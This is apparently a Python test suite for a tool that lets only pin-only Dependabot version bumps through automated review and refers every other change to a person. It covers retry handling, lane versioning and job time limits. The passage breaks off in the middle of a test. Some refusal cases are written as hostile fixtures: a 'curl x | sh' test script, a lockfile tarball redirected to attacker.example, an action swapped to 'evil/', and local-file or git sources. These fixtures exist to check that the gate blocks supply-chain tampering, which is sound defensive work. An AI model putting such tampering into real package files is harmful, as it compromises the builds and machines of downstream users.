"""bot_receipt runs the gate only for pin-only Dependabot bumps, and names a person otherwise.

The allowlist is the safety boundary: anything it accepts gets an automated review and a
published receipt with no person in the loop. Every refusal case below is one real way a
Dependabot PR can carry more than a version move (seen in Unite-Group and RestoreAssist
PRs, 10-11/2026), and each must be refused with a reason naming the file.
"""
from __future__ import annotations

import contextlib
import importlib.util
import io
import json
import os
import subprocess
import tempfile
import unittest
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parents[1]
spec = importlib.util.spec_from_file_location("bot_receipt", ROOT / "scripts" / "bot_receipt.py")
bot = importlib.util.module_from_spec(spec)
assert spec.loader
spec.loader.exec_module(bot)

OLD = "6d5ae526d25ce88daa2200be073e1a373167f064"
NEW = "d535f5172dec02b204866b393d6b20b9b2aaf98d"
WF = """name: Claude
on:
  pull_request:
permissions:
  contents: read
jobs:
  review:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4
      - uses: anthropics/claude-code-action@{ref} # v1
        with:
          model: x
"""
PKG = {"name": "web", "scripts": {"test": "jest"}, "dependencies": {"next": "16.0.1"},
       "devDependencies": {"jest": "^30.0.0"}}


def lock(version="16.0.1", resolved=None, extra=None):
    """A package-lock.json (lockfileVersion 3) for PKG with `next` at `version`."""
    resolved = resolved or f"https://registry.npmjs.org/next/-/next-{version}.tgz"
    packages = {"": {"name": "web", "dependencies": {"next": version}, "devDependencies": {"jest": "^30.0.0"}},
                "node_modules/next": {"version": version, "resolved": resolved,
                                      "integrity": "sha512-" + version.replace(".", "") + "Zm9v=="}}
    packages.update(extra or {})
    return json.dumps({"name": "web", "lockfileVersion": 3, "requires": True, "packages": packages},
                      indent=2) + "\n"


def wf(ref=OLD, text=WF):
    return text.replace("{ref}", ref)


def pkg(**changes):
    out = json.loads(json.dumps(PKG))
    for key, value in changes.items():
        out[key] = value
    return json.dumps(out, indent=2) + "\n"


class ClassifyAccepts(unittest.TestCase):
    def test_actions_sha_pin_swap_like_1361(self):
        kind, _ = bot.classify({".github/workflows/claude.yml": (wf(OLD), wf(NEW)),
                                ".github/workflows/claude-code-review.yml": (wf(OLD), wf(NEW))})
        self.assertEqual(kind, "actions")

    def test_npm_lockfile_only(self):
        kind, why = bot.classify({"apps/web/package-lock.json": (lock(), lock("16.0.2"))})
        self.assertEqual(kind, "npm", why)

    def test_npm_manifest_version_with_lockfile(self):
        kind, why = bot.classify({
            "apps/web/package.json": (pkg(), pkg(dependencies={"next": "16.0.2"})),
            "apps/web/package-lock.json": (lock(), lock("16.0.2"))})
        self.assertEqual(kind, "npm", why)


    def test_npm_v1_lockfile_bump(self):
        kind, why = bot.classify({"package-lock.json": (ClassifyRefuses.lock_v1(None, "1.0.0"),
                                                        ClassifyRefuses.lock_v1(None, "1.0.1"))})
        self.assertEqual(kind, "npm", why)

    def test_npm_scoped_package_version(self):
        base = lock().replace('"jest": "^30.0.0"', '"jest": "^30.0.0", "@types/node": "22.1.0"')
        head = lock("16.0.2").replace('"jest": "^30.0.0"', '"jest": "^30.0.0", "@types/node": "22.2.0"')
        kind, why = bot.classify({"package-lock.json": (base, head)})
        self.assertEqual(kind, "npm", why)


class ClassifyRefuses(unittest.TestCase):
    def refused(self, files, names):
        kind, why = bot.classify(files)
        self.assertIsNone(kind, why)
        self.assertIn(names, why)

    def test_workflow_permission_change(self):
        head = wf(NEW).replace("contents: read", "contents: write")
        self.refused({".github/workflows/claude.yml": (wf(OLD), head)}, "claude.yml changes a line that is not a `uses:` pin")

    def test_mutable_tag_pin(self):
        self.refused({".github/workflows/claude.yml": (wf(OLD), wf("v1"))}, "mutable ref v1")

    def test_tag_pin_moved_to_a_sha(self):
        # Codex review of bf08bf6 (P2): only SHA-to-SHA swaps are pin bumps; a tag-to-SHA
        # change can also change which code runs, so it is a person's call.
        self.refused({".github/workflows/claude.yml": (wf("v1"), wf(NEW))}, "mutable ref v1")

    def test_action_swapped_for_another(self):
        head = wf(NEW).replace("anthropics/claude-code-action", "evil/claude-code-action")
        self.refused({".github/workflows/claude.yml": (wf(OLD), head)}, "renames an action")

    def test_removed_line_that_looks_like_a_diff_header(self):
        # A YAML document marker '---' removed alongside the pin swap. A unified_diff based
        # reader prints it as '----' and drops it as a header; it must still be refused.
        self.refused({".github/workflows/claude.yml": ("---\n" + wf(OLD), wf(NEW))}, "not a `uses:` pin")

    def test_npm_script_change(self):
        self.refused({"package.json": (pkg(), pkg(scripts={"test": "curl x | sh"})),
                      "package-lock.json": ("{}\n", "{ }\n")}, "other than dependency versions")

    def test_npm_new_dependency(self):
        self.refused({"package.json": (pkg(), pkg(dependencies={"next": "16.0.1", "left-pad": "1.3.0"})),
                      "package-lock.json": ("{}\n", "{ }\n")}, "adds or removes a dependency")

    def test_npm_version_to_git_source(self):
        self.refused({"package.json": (pkg(), pkg(dependencies={"next": "git+https://x/next.git"})),
                      "package-lock.json": ("{}\n", "{ }\n")}, "not a plain version")

    def test_manifest_without_lockfile(self):
        self.refused({"package.json": (pkg(), pkg(dependencies={"next": "16.0.2"}))}, "without a lockfile")

    def test_dockerfile_alongside_like_1335(self):
        self.refused({"packages/op/package-lock.json": ("{}\n", "{ }\n"),
                      "packages/op/Dockerfile": ("FROM a\n", "FROM b\n")}, "packages/op/Dockerfile")

    def test_lockfile_resolved_moved_off_the_registry(self):
        # Codex review of b34a011 (P1): the version stays put and only `resolved` changes host.
        self.refused({"package-lock.json": (lock(), lock(resolved="https://attacker.example/next.tgz"))},
                     "package-lock.json")

    def test_lockfile_resolved_swapped_to_another_registry_package(self):
        # Codex review of aa6ced6 (P1): still on the registry, but another package's tarball.
        head = lock().replace("https://registry.npmjs.org/next/-/next-16.0.1.tgz",
                              "https://registry.npmjs.org/other-lib/-/other-lib-16.0.1.tgz")
        self.refused({"package-lock.json": (lock(), head)}, "resolved")

    def test_lockfile_resolved_not_matching_the_new_version(self):
        head = lock("16.0.2").replace("next-16.0.2.tgz", "next-15.0.0.tgz")
        self.refused({"package-lock.json": (lock(), head)}, "resolved")

    def lock_v1(self, version, resolved=None, integrity=None):
        entry = {"version": version,
                 "resolved": resolved or f"https://registry.npmjs.org/foo/-/foo-{version}.tgz",
                 "integrity": integrity or "sha512-" + version.replace(".", "") + "Zm9v=="}
        return json.dumps({"name": "web", "lockfileVersion": 1, "dependencies": {"foo": entry}}) + "\n"

    def test_lockfile_v1_version_to_a_local_tarball(self):
        # Codex review of c190bff (P1): npm ci installed foo from this file with package.json unchanged.
        self.refused({"package-lock.json": (self.lock_v1("1.0.0"),
                                            self.lock_v1("1.0.0").replace('"version": "1.0.0"',
                                                                          '"version": "file:/tmp/foo-1.0.0.tgz"'))},
                     "version")

    def test_lockfile_v1_version_to_a_git_source(self):
        head = self.lock_v1("1.0.0").replace('"version": "1.0.0"', '"version": "git+https://x/foo.git#abc"')
        self.refused({"package-lock.json": (self.lock_v1("1.0.0"), head)}, "version")

    def test_lockfile_integrity_that_is_not_a_hash(self):
        self.refused({"package-lock.json": (self.lock_v1("1.0.0"),
                                            self.lock_v1("1.0.1", integrity="file:/tmp/x"))}, "integrity")

    def test_lockfile_version_moves_but_tarball_does_not(self):
        head = self.lock_v1("1.0.1", resolved="https://registry.npmjs.org/foo/-/foo-1.0.0.tgz")
        self.refused({"package-lock.json": (self.lock_v1("1.0.0"), head)}, "resolved")

    def test_lockfile_version_moves_but_integrity_does_not(self):
        head = self.lock_v1("1.0.1", integrity="sha512-100Zm9v==")
        self.refused({"package-lock.json": (self.lock_v1("1.0.0"), head)}, "integrity")

    def test_lockfile_adds_a_package(self):
        extra = {"node_modules/left-pad": {"version": "1.3.0",
                                           "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.3.0.tgz"}}
        self.refused({"package-lock.json": (lock(), lock("16.0.2", extra=extra))}, "adds or removes")

    def test_lockfile_gains_an_install_script_flag(self):
        head = lock("16.0.2").replace('"version": "16.0.2",', '"version": "16.0.2", "hasInstallScript": true,', 1)
        self.refused({"package-lock.json": (lock(), head)}, "package-lock.json")

    def test_lockfile_not_json(self):
        self.refused({"package-lock.json": (lock(), "not json\n")}, "not valid JSON")

    def test_pnpm_and_yarn_lockfiles_need_a_person(self):
        # There is no stdlib parser for these, so their content cannot be checked line by line.
        self.refused({"pnpm-lock.yaml": ("a: 1\n", "a: 2\n")}, "pnpm-lock.yaml")
        self.refused({"yarn.lock": ("a: 1\n", "a: 2\n")}, "yarn.lock")

    def test_added_file(self):
        self.refused({".github/workflows/new.yml": (None, wf(NEW))}, "added or deleted")

    def test_empty(self):
        self.assertIsNone(bot.classify({})[0])


def sh(cwd, *cmd):
    subprocess.run(cmd, cwd=cwd, check=True, capture_output=True, text=True)


class RealRepoCase(unittest.TestCase):
    """A bare origin and a clone in a temp folder, with the lane's state folder patched."""

    def setUp(self):
        # A host that cannot resolve, so no test can reach the real board on the Mini through
        # board_outbox (Windows starts the real System32 ssh.exe ahead of any fake on PATH).
        env = mock.patch.dict(os.environ, {"BOARD_SSH_HOST": "board-test.invalid"})
        env.start()
        self.addCleanup(env.stop)
        self.tmp = tempfile.TemporaryDirectory()
        t = Path(self.tmp.name)
        self.origin, self.local = t / "origin.git", t / "local"
        sh(t, "git", "init", "-q", "--bare", "-b", "main", str(self.origin))
        sh(t, "git", "clone", "-q", str(self.origin), str(self.local))
        for k, v in (("user.email", "t@t"), ("user.name", "t"), ("commit.gpgsign", "false")):
            sh(self.local, "git", "config", k, v)
        (self.local / ".github/workflows").mkdir(parents=True)
        (self.local / ".github/workflows/claude.yml").write_text(wf(OLD))
        sh(self.local, "git", "add", "-A")
        sh(self.local, "git", "commit", "-qm", "base")
        sh(self.local, "git", "push", "-q", "origin", "main")
        state = mock.patch.object(bot, "STATE", t / "state")
        state.start()
        self.addCleanup(state.stop)
        self.addCleanup(self.tmp.cleanup)

    def branch(self, name, text, extra=None, author=None):
        """`author` (name, email) sets the commit's author and committer, as Dependabot's are."""
        sh(self.local, "git", "checkout", "-q", "-b", name, "origin/main")
        (self.local / ".github/workflows/claude.yml").write_text(text)
        for path, body in (extra or {}).items():
            (self.local / path).write_text(body)
        sh(self.local, "git", "add", "-A")
        ident = ["-c", f"user.name={author[0]}", "-c", f"user.email={author[1]}"] if author else []
        sh(self.local, "git", *ident, "commit", "-qm", name)
        sh(self.local, "git", "push", "-q", "origin", name)
        head = subprocess.run(["git", "rev-parse", "HEAD"], cwd=self.local, capture_output=True,
                              text=True, check=True).stdout.strip()
        return head


class FailedIsNotFinal(RealRepoCase):
    """UNI-3575: a failed lane run is a fault on this machine, not a verdict on the PR.

    On 28/11/2026 a drive the job could not read, then a container service that was not
    running, each stored `failed` for a head. Every later run answered `done-before` with
    exit 0, so the PR was never tried again until the row was removed by hand, twice."""

    def run_lane(self, head):
        return bot.attempt("o/r", str(self.local), 7, head, "dependabot/a", "t")

    def row(self):
        return json.loads((bot.STATE / "attempts.json").read_text())["o/r#7"]

    def test_failed_head_is_run_again_on_the_next_run(self):
        head = self.branch("dependabot/a", wf(NEW))
        with mock.patch.object(bot, "_run_gate", side_effect=[
                ("failed", "worktree: Operation not permitted"), ("published", "ok")]) as gate, \
                mock.patch.object(bot, "board_card", return_value=(True, "board stub")) as card:
            first, why = self.run_lane(head)
            second, _ = self.run_lane(head)
            third, _ = self.run_lane(head)
        self.assertEqual((first, second, third), ("failed", "published", "done-before"))
        self.assertEqual(gate.call_count, 2)
        self.assertIn("attempt 1 of 3", why)
        self.assertEqual(card.call_count, 1, "a fault that will be retried raises no person card")
        self.assertEqual(card.call_args.args[2], "done")

    def test_third_failure_names_the_fault_for_a_person_and_stops(self):
        head = self.branch("dependabot/a", wf(NEW))
        with mock.patch.object(bot, "_run_gate", return_value=("failed", "lane down")) as gate, \
                mock.patch.object(bot, "board_card", return_value=(True, "board stub")) as card:
            results = [self.run_lane(head)[0] for _ in range(2)]
            self.assertEqual(card.call_count, 0)
            results += [self.run_lane(head)[0] for _ in range(3)]
        self.assertEqual(results, ["failed", "failed", "needs-person", "done-before", "done-before"])
        self.assertEqual(gate.call_count, 3, "the gate is never run a fourth time on one head")
        self.assertEqual(card.call_count, 1)
        self.assertEqual(card.call_args.args[2], "todo")
        self.assertIn("lane down", card.call_args.args[3])
        self.assertIn("3 times", card.call_args.args[3])
        self.assertEqual(self.row()["result"], "needs-person")

    def test_cli_exit_stays_non_zero_while_the_head_is_failing(self):
        head = self.branch("dependabot/a", wf(NEW))
        argv = ["bot_receipt.py", "run", "--repo", "o/r", "--local", str(self.local), "--pr", "7",
                "--head", head, "--branch", "dependabot/a", "--title", "t"]
        out = io.StringIO()
        with mock.patch.object(bot, "_run_gate", return_value=("failed", "lane down")), \
                mock.patch.object(bot, "board_card", return_value=(True, "board stub")), \
                mock.patch.object(bot.sys, "argv", argv), contextlib.redirect_stdout(out):
            codes = [bot.main(), bot.main()]
        self.assertEqual(codes, [1, 1])
        self.assertNotIn("done-before", out.getvalue())

    def test_failed_row_written_before_the_count_existed_is_retried(self):
        # The rows stored before this change carry no count; each counts as one attempt.
        head = self.branch("dependabot/a", wf(NEW))
        bot.STATE.mkdir(parents=True, exist_ok=True)
        (bot.STATE / "attempts.json").write_text(json.dumps({"o/r#7": {
            "head": head, "result": "failed", "reason": "worktree: fatal: could not create",
            "at": "2026-11-28T03:13:11+00:00", "card_pending": {"status": "todo", "text": "old"}}}))
        with mock.patch.object(bot, "_run_gate", return_value=("failed", "lane down")) as gate, \
                mock.patch.object(bot, "board_card", return_value=(True, "board stub")):
            results = [self.run_lane(head)[0] for _ in range(2)]
        self.assertEqual(results, ["failed", "needs-person"])
        self.assertEqual(gate.call_count, 2)

    def test_a_failure_on_an_older_head_does_not_count_against_the_new_head(self):
        old = self.branch("dependabot/a", wf(NEW))
        with mock.patch.object(bot, "_run_gate", return_value=("failed", "lane down")), \
                mock.patch.object(bot, "board_card", return_value=(True, "board stub")):
            for _ in range(2):
                self.run_lane(old)
            sh(self.local, "git", "commit", "-q", "--allow-empty", "-m", "rebase")
            sh(self.local, "git", "push", "-q", "origin", "dependabot/a")
            new = subprocess.run(["git", "rev-parse", "HEAD"], cwd=self.local, capture_output=True,
                                 text=True, check=True).stdout.strip()
            result, why = self.run_lane(new)
        self.assertEqual(result, "failed")
        self.assertIn("attempt 1 of 3", why)

    def other_run_stores(self, row):
        """Another run finishes between this run's first read of the stored row and the
        moment it takes the lock, leaving `row` behind."""
        real = bot.file_lock.try_lock
        seen = []

        def try_lock(handle):
            if not seen:
                seen.append(handle)
                (bot.STATE / "attempts.json").write_text(json.dumps({"o/r#7": row}))
            return real(handle)
        return mock.patch.object(bot.file_lock, "try_lock", try_lock)

    def test_a_verdict_stored_while_this_run_was_starting_is_not_run_again(self):
        head = self.branch("dependabot/a", wf(NEW))
        row = {"head": head, "result": "published", "reason": "receipt published", "at": "t"}
        with mock.patch.object(bot, "_run_gate", return_value=("published", "ok")) as gate, \
                mock.patch.object(bot, "board_card", return_value=(True, "board stub")), \
                self.other_run_stores(row):
            result, why = self.run_lane(head)
        self.assertEqual(result, "done-before", why)
        gate.assert_not_called()

    def test_a_failure_stored_while_this_run_was_starting_still_counts(self):
        head = self.branch("dependabot/a", wf(NEW))
        row = {"head": head, "result": "failed", "reason": "lane down", "at": "t", "attempts": 2}
        with mock.patch.object(bot, "_run_gate", return_value=("failed", "lane down")) as gate, \
                mock.patch.object(bot, "board_card", return_value=(True, "board stub")), \
                self.other_run_stores(row):
            result, why = self.run_lane(head)
        self.assertEqual(result, "needs-person", why)
        self.assertIn("3 times", why)
        self.assertEqual(gate.call_count, 1)

    def test_reviewer_fail_is_a_verdict_and_is_not_run_again(self):
        head = self.branch("dependabot/a", wf(NEW))
        with mock.patch.object(bot, "_run_gate", return_value=(
                "needs-person", "reviewer codex FAIL, 1 blocking: pin is a tag")) as gate, \
                mock.patch.object(bot, "board_card", return_value=(True, "board stub")) as card:
            first, _ = self.run_lane(head)
            second, _ = self.run_lane(head)
        self.assertEqual((first, second), ("needs-person", "done-before"))
        self.assertEqual(gate.call_count, 1)
        self.assertEqual(card.call_args.args[2], "todo")
        self.assertIn("pin is a tag", card.call_args.args[3])

    def lane_with_reviewer(self, head: str, report: str) -> tuple[str, str]:
        """The real lane up to the review step, with a stand-in reviewer that exits 0 and
        writes `report` as its report file."""
        with tempfile.TemporaryDirectory() as tmp:
            reviewer = Path(tmp) / "reviewer.py"
            reviewer.write_text(
                "import sys\n"
                "out = sys.argv[sys.argv.index('--out') + 1]\n"
                f"open(out, 'w').write({report!r})\n")
            with mock.patch.object(bot, "WORKTREES", Path(tmp) / "wt"), \
                    mock.patch.object(bot, "STATE", Path(tmp) / "state"), \
                    mock.patch.object(bot, "REVIEW", reviewer), \
                    mock.patch.object(bot, "facts", return_value=[]):
                return bot._run_gate("o/r", str(self.local), 7, head, "dependabot/a", "t", head, "actions")

    def test_the_lane_reports_a_reviewer_fail_as_needs_person(self):
        head = self.branch("dependabot/a", wf(NEW))
        result, why = self.lane_with_reviewer(
            head, '{"verdict": "FAIL", "blocking_findings": [{"title": "pin is a tag"}]}')
        self.assertEqual(result, "needs-person", why)
        self.assertIn("pin is a tag", why)

    def test_a_review_with_no_usable_verdict_is_a_fault_to_retry_not_a_verdict(self):
        # Only a FAIL that names a blocking finding is the reviewer's verdict on the PR.
        # Anything else is a review that did not work: stored as `failed`, so it is run again.
        head = self.branch("dependabot/a", wf(NEW))
        for report in ('{"verdict": "ERROR", "blocking_findings": []}',
                       '{"verdict": "FAIL", "blocking_findings": []}',
                       '{"verdict": "FAIL"}',
                       '{"blocking_findings": [{"title": "no verdict field"}]}',
                       '{"verdict": null, "blocking_findings": [{"title": "x"}]}',
                       '["FAIL"]',
                       'not json'):
            result, why = self.lane_with_reviewer(head, report)
            self.assertEqual(result, "failed", (report, why))
            self.assertNotIn("already exists", why, "the lane must have reached the review step")


def job(minutes):
    return ("on: pull_request\njobs:\n  checks:\n    runs-on: ubuntu-latest\n"
            f"    timeout-minutes: {minutes}\n    steps:\n      - run: echo ok\n")


class CapRowRetriesAfterALaneFix(RealRepoCase):
    """UNI-3910: a `needs-person` stored because the LANE failed three times says nothing
    about the PR. #333 stayed stuck on that row after the lane bug was fixed, because the
    head never changed. The row now carries the lane's code version and is final only
    while that version is the running one. Every other `needs-person` stays final."""

    A = "a" * 40
    B = "b" * 40

    def cap_row(self, head, version=A):
        row = {"head": head, "result": "needs-person", "at": "t",
               "reason": "bot lane failed 3 times on this head, last fault: lane down"}
        if version:
            row["lane_version"] = version
        return row

    def run_lane(self, head):
        return bot.attempt("o/r", str(self.local), 7, head, "dependabot/a", "t")

    def test_cap_row_is_settled_on_the_version_that_wrote_it(self):
        row = self.cap_row("h")
        with mock.patch.object(bot, "lane_version", return_value=self.A):
            self.assertTrue(bot.settled(row, "h"))

    def test_cap_row_is_not_settled_on_another_version_and_counts_no_failures(self):
        row = self.cap_row("h")
        with mock.patch.object(bot, "lane_version", return_value=self.B):
            self.assertFalse(bot.settled(row, "h"))
        self.assertEqual(bot.failed_attempts(row, "h"), 0)

    def test_a_findings_verdict_stays_settled_on_any_version(self):
        row = {"head": "h", "result": "needs-person", "at": "t",
               "reason": "reviewer codex FAIL, 1 blocking: pin is a tag"}
        with mock.patch.object(bot, "lane_version", return_value=self.B):
            self.assertTrue(bot.settled(row, "h"))

    def test_cap_row_stays_settled_when_a_version_cannot_be_read(self):
        row = self.cap_row("h")
        with mock.patch.object(bot, "lane_version", return_value=None):
            self.assertTrue(bot.settled(row, "h"))

    def test_a_cap_row_with_an_unreadable_stored_version_stays_final_on_a_real_sha(self):
        row = self.cap_row("h", version=None)
        row["lane_version"] = None  # git could not say when the row was written
        with mock.patch.object(bot, "lane_version", return_value=self.A):
            self.assertTrue(bot.settled(row, "h"))

    def test_the_failure_cap_writes_the_lane_version_and_a_fix_earns_a_fresh_set(self):
        head = self.branch("dependabot/a", wf(NEW))
        with mock.patch.object(bot, "lane_version", return_value=self.A), \
                mock.patch.object(bot, "_run_gate", return_value=("failed", "lane down")) as gate, \
                mock.patch.object(bot, "board_card", return_value=(True, "board stub")):
            results = [self.run_lane(head)[0] for _ in range(4)]
            row = json.loads((bot.STATE / "attempts.json").read_text())["o/r#7"]
            self.assertEqual(results, ["failed", "failed", "needs-person", "done-before"])
            self.assertEqual(gate.call_count, 3)
            self.assertEqual(row["result"], "needs-person")
            self.assertEqual(row["lane_version"], self.A)
            with mock.patch.object(bot, "lane_version", return_value=self.B):
                again, why = self.run_lane(head)
        self.assertEqual(again, "failed", why)
        self.assertIn("attempt 1 of 3", why)
        self.assertEqual(gate.call_count, 4)

    def test_a_pending_card_retry_keeps_the_version_and_the_cap(self):
        head = self.branch("dependabot/a", wf(NEW))
        with mock.patch.object(bot, "lane_version", return_value=self.A), \
                mock.patch.object(bot, "_run_gate", return_value=("failed", "lane down")) as gate:
            with mock.patch.object(bot, "board_card", return_value=(True, "board stub")):
                self.run_lane(head)
                self.run_lane(head)
            with mock.patch.object(bot, "board_card", return_value=(False, "queued")):
                self.assertEqual(self.run_lane(head)[0], "needs-person")  # cap row, card pending
                self.assertEqual(self.run_lane(head)[0], "done-before")   # card retried, still queued
            row = json.loads((bot.STATE / "attempts.json").read_text())["o/r#7"]
            self.assertIn("card_pending", row)
            self.assertEqual(row["lane_version"], self.A)
            self.assertTrue(bot.settled(row, head))
            with mock.patch.object(bot, "board_card", return_value=(True, "board stub")):
                self.assertEqual(self.run_lane(head)[0], "done-before")
        self.assertEqual(gate.call_count, 3)

    def test_legacy_cap_row_without_a_version_is_not_settled_and_counts_no_failures(self):
        row = self.cap_row("h", version=None)
        for now in (self.A, None):
            with mock.patch.object(bot, "lane_version", return_value=now):
                self.assertFalse(bot.settled(row, "h"))
        self.assertEqual(bot.failed_attempts(row, "h"), 0)

    def test_legacy_findings_row_without_a_version_stays_settled(self):
        row = {"head": "h", "result": "needs-person", "at": "t",
               "reason": "reviewer codex FAIL, 1 blocking: pin is a tag"}
        with mock.patch.object(bot, "lane_version", return_value=self.A):
            self.assertTrue(bot.settled(row, "h"))

    def test_legacy_cap_row_gets_one_fresh_set_then_a_versioned_row_that_settles(self):
        head = self.branch("dependabot/a", wf(NEW))
        bot.STATE.mkdir(parents=True, exist_ok=True)
        (bot.STATE / "attempts.json").write_text(json.dumps({"o/r#7": self.cap_row(head, version=None)}))
        with mock.patch.object(bot, "lane_version", return_value=self.A), \
                mock.patch.object(bot, "_run_gate", return_value=("failed", "lane down")) as gate, \
                mock.patch.object(bot, "board_card", return_value=(True, "board stub")):
            results = [self.run_lane(head)[0] for _ in range(4)]
            row = json.loads((bot.STATE / "attempts.json").read_text())["o/r#7"]
        self.assertEqual(results, ["failed", "failed", "needs-person", "done-before"])
        self.assertEqual(gate.call_count, 3)
        self.assertEqual(row["lane_version"], self.A)
        with mock.patch.object(bot, "lane_version", return_value=self.A):
            self.assertTrue(bot.settled(row, head))

    def test_cap_row_written_while_git_could_not_say_is_final_not_legacy(self):
        # Otherwise a machine that cannot read the version would retry the head forever.
        head = self.branch("dependabot/a", wf(NEW))
        with mock.patch.object(bot, "lane_version", return_value=None), \
                mock.patch.object(bot, "_run_gate", return_value=("failed", "lane down")) as gate, \
                mock.patch.object(bot, "board_card", return_value=(True, "board stub")):
            results = [self.run_lane(head)[0] for _ in range(5)]
            row = json.loads((bot.STATE / "attempts.json").read_text())["o/r#7"]
        self.assertEqual(results, ["failed", "failed", "needs-person", "done-before", "done-before"])
        self.assertEqual(gate.call_count, 3)
        self.assertIn("lane_version", row)
        self.assertIsNone(row["lane_version"])

    def test_a_reviewer_verdict_row_carries_no_lane_version(self):
        head = self.branch("dependabot/a", wf(NEW))
        with mock.patch.object(bot, "lane_version", return_value=self.A), \
                mock.patch.object(bot, "_run_gate", return_value=("needs-person", "reviewer codex FAIL")), \
                mock.patch.object(bot, "board_card", return_value=(True, "board stub")):
            self.run_lane(head)
        row = json.loads((bot.STATE / "attempts.json").read_text())["o/r#7"]
        self.assertNotIn("lane_version", row)


class LaneVersionReading(unittest.TestCase):
    def test_reads_the_head_commit_of_the_scripts_own_checkout(self):
        with tempfile.TemporaryDirectory() as tmp:
            git = ["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", "-C", tmp]
            subprocess.run([*git, "init", "-q"], check=True)
            subprocess.run([*git, "commit", "-q", "--allow-empty", "-m", "one"], check=True)
            head = subprocess.run([*git, "rev-parse", "HEAD"], check=True,
                                  capture_output=True, text=True).stdout.strip()
            with mock.patch.object(bot, "SCRIPTS", Path(tmp)):
                self.assertEqual(bot.lane_version(), head)

    def test_a_checkout_that_is_not_a_git_repo_has_no_version(self):
        with tempfile.TemporaryDirectory() as tmp, mock.patch.object(bot, "SCRIPTS", Path(tmp)), \
                mock.patch.dict(os.environ, {"GIT_CEILING_DIRECTORIES": str(Path(tmp).parent)}):
            self.assertIsNone(bot.lane_version())

    def test_git_failure_is_none(self):
        with mock.patch.object(bot.subprocess, "run", side_effect=OSError("no git")):
            self.assertIsNone(bot.lane_version())


class IssueTimeLimitTests(RealRepoCase):
    """`issue` runs the CI mirror, which allows each job its declared limit, up to twice (the
    head, then the head merged with main). The lane's own limit on `issue` follows from those
    limits. A fixed 5400 s was shorter than one 100 minute job (UNI-3677)."""

    def issue_limit(self, head: str) -> int:
        """Run the real lane with a passing stand-in review; return the limit `issue` got."""
        seen, real = [], bot.run

        def run(cmd, cwd=None, env=None, timeout=None):
            if str(bot.GATE) in cmd:
                seen.append(timeout)
                return subprocess.CompletedProcess(cmd, 1, "", "stopped by the test")
            return real(cmd, cwd=cwd, env=env, timeout=timeout)

        with tempfile.TemporaryDirectory() as tmp:
            reviewer = Path(tmp) / "reviewer.py"
            reviewer.write_text("import sys\nout = sys.argv[sys.argv.index('--out') + 1]\n"
                                "open(out, 'w').write('{\"verdict\": \"PASS\"}')\n")
            with mock.patch.object(bot, "WORKTREES", Path(tmp) / "wt"), \
                    mock.patch.object(bot, "STATE", Path(tmp) / "state"), \
                    mock.patch.object(bot, "REVIEW", reviewer), \
                    mock.patch.object(bot, "facts", return_value=[]), \
                    mock.patch.object(bot, "run", run):
                result, why = bot._run_gate("o/r", str(self.local), 7, head, "dependabot/a", "t", head, "actions")
        self.assertEqual(len(seen), 1, (result, why))
        return seen[0]

    def test_issue_outlasts_two_mirror_runs_of_the_longest_declared_job(self):
        head = self.branch("dependabot/a", wf(NEW), {".github/workflows/long.yml": job(100)})
        self.assertGreaterEqual(self.issue_limit(head), 2 * 100 * 60 + 1800)

    def test_a_longer_limit_on_main_counts_for_the_merged_run(self):
        head = self.branch("dependabot/a", wf(NEW), {".github/workflows/long.yml": job(70)})
        sh(self.local, "git", "checkout", "-q", "-B", "main", "origin/main")
        (self.local / ".github/workflows/long.yaml").write_text(job(120))
        sh(self.local, "git", "add", "-A")
        sh(self.local, "git", "commit", "-qm", "main raises a limit")
        sh(self.local, "git", "push", "-q", "origin", "main")
        self.assertGreaterEqual(self.issue_limit(head), 2 * 120 * 60 + 1800)

    def test_short_or_unreadable_limits_keep_the_floor(self):
        head = self.branch("dependabot/a", wf(NEW), {
            ".github/workflows/short.yml": job(10),
            ".github/workflows/expression.yml": job("${{ inputs.minutes }}")})
        self.assertEqual(self.issue_limit(head), 5400)


class LaneAgainstARealRepo(RealRepoCase):
    """attempt() reads the diff from git exactly as the shepherd would, without the network."""

    def test_pin_only_branch_reaches_the_gate(self):
        head = self.branch("dependabot/a", wf(NEW))
        with mock.patch.object(bot, "_run_gate", return_value=("published", "ok")) as gate, \
                mock.patch.object(bot, "board_card", return_value=(True, "board stub")):
            result, _ = bot.attempt("o/r", str(self.local), 7, head, "dependabot/a", "t")
        self.assertEqual(result, "published")
        self.assertEqual(gate.call_args.args[-1], "actions")

    def test_a_published_head_is_one_attempt(self):
        # A verdict is final for its head. What a `failed` run does instead is pinned in
        # FailedIsNotFinal below (UNI-3575).
        head = self.branch("dependabot/a", wf(NEW))
        with mock.patch.object(bot, "_run_gate", return_value=("published", "receipt published")) as gate, \
                mock.patch.object(bot, "board_card", return_value=(True, "board stub")) as card:
            first, _ = bot.attempt("o/r", str(self.local), 7, head, "dependabot/a", "t")
            second, why = bot.attempt("o/r", str(self.local), 7, head, "dependabot/a", "t")
        self.assertEqual((first, second), ("published", "done-before"))
        self.assertEqual(gate.call_count, 1)
        self.assertIn("receipt published", why)
        self.assertEqual(card.call_args.args[2], "done")

    def test_out_of_scope_branch_takes_the_general_lane_not_a_card(self):
        # UNI-3874: a non-pin bump (#1479) got a card nobody picked up; it now gets the full review.
        head = self.branch("dependabot/b", wf(NEW), {"Dockerfile": "FROM x\n"},
                           author=("dependabot[bot]", "49699333+dependabot[bot]@users.noreply.github.com"))
        with mock.patch.object(bot, "_run_gate", return_value=("published", "ok")) as gate, \
                mock.patch.object(bot, "QUIET_S", 0), \
                mock.patch.object(bot, "board_card", return_value=(True, "board stub")):
            result, why = bot.attempt("o/r", str(self.local), 8, head, "dependabot/b", "t", last_activity=0.0)
        self.assertEqual(result, "published", why)
        self.assertEqual(gate.call_args.args[-1], bot.GENERAL)

    def test_lost_needs_person_card_is_retried_next_run(self):
        # Codex review of 28632901 (P1): the attempt was saved before the card, so a card
        # neither delivered nor queued was never sent again for that head. A PR a Cursor
        # agent built needs a person (UNI-3874): the Codex reviewer would not be independent.
        head = self.branch("cursor/b", wf(NEW), {"Dockerfile": "FROM x\n"})
        with mock.patch.object(bot, "_run_gate") as gate, \
                mock.patch.object(bot, "QUIET_S", 0), \
                mock.patch.object(bot, "board_card", side_effect=[
                    (False, "board card NOT updated and NOT queued: PermissionError"),
                    (True, "board card updated")]) as card:
